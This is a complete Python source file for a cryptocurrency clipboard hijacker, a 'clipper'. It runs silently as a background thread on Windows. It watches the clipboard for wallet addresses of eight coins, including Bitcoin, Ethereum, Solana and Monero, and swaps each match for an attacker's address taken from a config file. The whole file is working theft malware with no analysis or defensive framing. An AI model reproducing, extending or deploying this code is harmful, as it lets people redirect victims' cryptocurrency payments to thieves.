# clipper.py
import time, threading, re
from config import CLIP_ADDRS

try:
    import win32clipboard as cb
except Exception:
    cb = None

PATTERNS = {
    "BTC": re.compile(r"\b(bc1[a-z0-9]{25,62}|[13][a-km-zA-HJ-NP-Z1-9]{25,34})\b"),
    "ETH": re.compile(r"\b0x[a-fA-F0-9]{40}\b"),
    "TRX": re.compile(r"\bT[a-zA-Z0-9]{33}\b"),
    "SOL": re.compile(r"\b[1-9A-HJ-NP-Za-km-z]{32,44}\b"),
    "TON": re.compile(r"\bEQ[a-zA-Z0-9_-]{46}\b|\bUQ[a-zA-Z0-9_-]{46}\b"),
    "LTC": re.compile(r"\b[LM3][a-km-zA-HJ-NP-Z1-9]{26,33}\b"),
    "DOGE": re.compile(r"\bD[5-9A-HJ-NP-U][1-9A-HJ-NP-Za-km-z]{32}\b"),
    "XMR": re.compile(r"\b4[0-9AB][1-9A-HJ-NP-Za-km-z]{93}\b"),
}

class Clipper:
    def __init__(self):
        self.running = False
        self.last = ""

    def _loop(self):
        if not cb:
            return
        while self.running:
            try:
                cb.OpenClipboard()
                try:
                    data = cb.GetClipboardData(13)  # CF_UNICODETEXT
                except Exception:
                    data = ""
                cb.CloseClipboard()

                if data and data != self.last:
                    for coin, pat in PATTERNS.items():
                        if pat.search(data):
                            new = CLIP_ADDRS.get(coin, "")
                            if new and new != data:
                                cb.OpenClipboard()
                                cb.EmptyClipboard()
                                cb.SetClipboardText(new, 13)
                                cb.CloseClipboard()
                                self.last = new
                            break
                time.sleep(1.0)
            except Exception:
                time.sleep(1.0)

    def start(self):
        self.running = True
        threading.Thread(target=self._loop, daemon=True).start()

    def stop(self):
        self.running = False
